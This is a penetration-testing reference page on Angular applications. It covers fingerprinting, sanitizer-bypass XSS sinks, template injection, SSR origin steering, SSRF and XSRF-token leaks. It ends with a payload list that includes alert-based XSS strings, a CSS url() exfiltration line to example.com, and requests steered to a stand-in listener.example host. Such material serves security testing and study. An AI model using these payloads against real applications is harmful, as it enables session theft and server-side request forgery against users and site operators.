# Angular Client- and Server-Side Security

`network-services-pentesting/pentesting-web/angular.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/angular.md)

> Angular fingerprinting plus its XSS/open-redirect/SSRF/XSRF attack surface: sanitizer-bypass sinks, template injection, DOM/Angular-class XSS, and a set of SSR and HttpClient advisory classes.

## Fire when you see (fingerprints)
- Compiled bundle named [id].main.js in DevTools Sources, often with //# sourceMappingURL=[id].main.js.map
- angular.json / tsconfig.json with sourceMap option; ng build --source-map artifacts
- Template binding syntax in markup: [prop]=, (event)=, [()] two-way, {{ }} interpolation, [attr.x], [class.x], [style.x]
- @Component/@NgModule/@Injectable decorators, AppComponent/AppModule/RouterModule in source maps
- ng-* attributes, _ngcontent-* attribute prefixes on rendered elements
- SSR hydration marker <script id="ng-state"> in server-rendered HTML
- @angular/platform-server (Angular Universal) deployments making relative HttpClient calls
- X-XSRF-TOKEN header attached by HttpClient on mutating requests


## Detection
- Open DevTools Sources/Debugger, look for [id].main.js and attempt to fetch the .map; if hidden:true, inspect compiled JS directly for insecure patterns
- Grep source maps/compiled JS for bypassSecurityTrust* calls, innerHTML/outerHTML/srcdoc bindings, ElementRef.nativeElement, Renderer2.setAttribute/setProperty, document.write/createElement, jQuery .html()/.parseHTML()
- Search templates for SVG <script> with href/xlink:href bound to data, and i18n-href/i18n-action/i18n-formaction/i18n-src markers on URL attributes
- Probe interpolation sink with {{1+1}} -> renders 2 indicates template compiled at runtime (template injection)
- For SSR: diff raw HTTP response vs hydrated DOM; read <script id=ng-state> across two accounts + anonymous to spot leaked fields
- Send X-Forwarded-Host: controlled-listener with cache-buster to SSR app and watch listener for server-side fetch


## Exploitation
- Sanitizer bypass via DomSanitizer.bypassSecurityTrust{Url,ResourceUrl,Html,Script,Style} with untrusted input (javascript: URLs, svg onclick, CSS url() exfil)
- Wrong SecurityContext in sanitize() (e.g. SecurityContext.URL applied to HTML) -> XSS
- HTML injection through [innerHTML]/[outerHTML]/iframe srcdoc; escalate when sanitizer discrepancy/unsafe sink found
- Client-side template injection: attacker input concatenated into a compiled template -> constructor.constructor('alert(1)')() RCE-in-JS
- SSR/Angular Universal template injection (same template language); third-party engines (Pug/Handlebars) add SSTI
- DOM-interface XSS: document.write(<script>), createElement('script'), img+onerror
- Angular-class XSS: ElementRef.nativeElement.appendChild(script), Renderer2.setAttribute(onerror)/setProperty(innerHTML)
- jQuery sinks used alongside Angular: $().html(<script>), $.parseHTML(<img onerror>)
- Open redirect via window/document.location.href/.assign/.replace, window.open(), @Inject(DOCUMENT) document.location


## Escalation
- XSS in another user's context (benign alert/DOM marker proof) -> session/token actions
- Open redirect -> javascript: scheme DOM XSS where location sinks are controlled
- SSR origin steering via Host/X-Forwarded-* -> SSRF if outbound carries Authorization; test double-port Host listener.example:80:80 to skip allowedHosts validation
- Transfer-cache leak: shared cache serves one account's ng-state HttpClient responses to another (withRequestsMadeViaParent)
- XSRF token leak cross-origin: pass attacker URL /\listener.example/path to HttpClient.post(); browser treats backslash as slash, interceptor attaches X-XSRF-TOKEN (needs permissive CORS)


## Bypasses
- hidden:true only omits sourceMappingURL pointer; compiled JS still retrievable
- Older Angular compiler did not classify SVG script href/xlink:href as executable RESOURCE_URL
- i18n-<attribute> marker bypassed URL sanitizer on URL-bearing attributes
- SSR strict URL parser skipped allowlist while DOM parser accepted double-port host
- Backslash URL parser differential: regex abs-URL check disagrees with browser parser


## Payloads
```
this.sanitizer.bypassSecurityTrustUrl('javascript:alert()')
bypassSecurityTrustHtml("<svg onclick=alert('x') style=display:block>blah</svg>")
bypassSecurityTrustStyle('background-image: url(https://example.com/exfil/a)')
{{constructor.constructor('alert(1)')()}}
</noscript><img src=x onerror=alert(1)> (SSR fallback raw-content in noscript/iframe/noembed/noframes)
javascript:alert(1) through an i18n-href-marked URL attribute
data:text/javascript,alert(1) on SVG <script href>
X-Forwarded-Host: listener.example (SSR origin steering); Host: listener.example:80:80
HttpClient.post('/\\listener.example/path') vs //listener.example/path
```


## Tools
- Chrome DevTools Sources/Debugger
- PayloadsAllTheThings XSS in Angular
- phpggc (n/a) — none specific; browser + Burp for listener callbacks


## Notes
- Angular is client-side framework; provides no server-side protection and does not stop open redirects/application-logic flaws
- Interpolation {{ }} performs context-sensitive encoding (treats input as text); property binding sanitizes per SecurityContext
- 6 SecurityContexts: None, HTML, STYLE, URL, SCRIPT, RESOURCE_URL
- <script> inserted via innerHTML/bypassSecurityTrustHtml/Script does not execute due to DOM insertion semantics
- Location service go()/replaceState()/prepareExternalUrl() and Router do not yield external open redirect (stay in-domain)
- Renderer2 setStyle/createComment/setValue had no valid XSS vectors found
- SSR advisories cited: GHSA-vpx6-8pjr-4g3v (fallback serialization), GHSA-x288-3778-4hhx (origin steering), GHSA-xrxm-cp7j-8xf6 (double-port), GHSA-p297-fm68-3q8c (transfer-cache), GHSA-jfgx-762w-99vr (XSRF leak), GHSA-jrmj-c5cx-3cw6 (SVG), GHSA-g93w-mfhg-p222 (i18n)


## Related
- pentesting-web/xss-cross-site-scripting/dom-xss.md
- ssr-meta-frameworks.md
- pentesting-web/mass-assignment-cwe-915.md

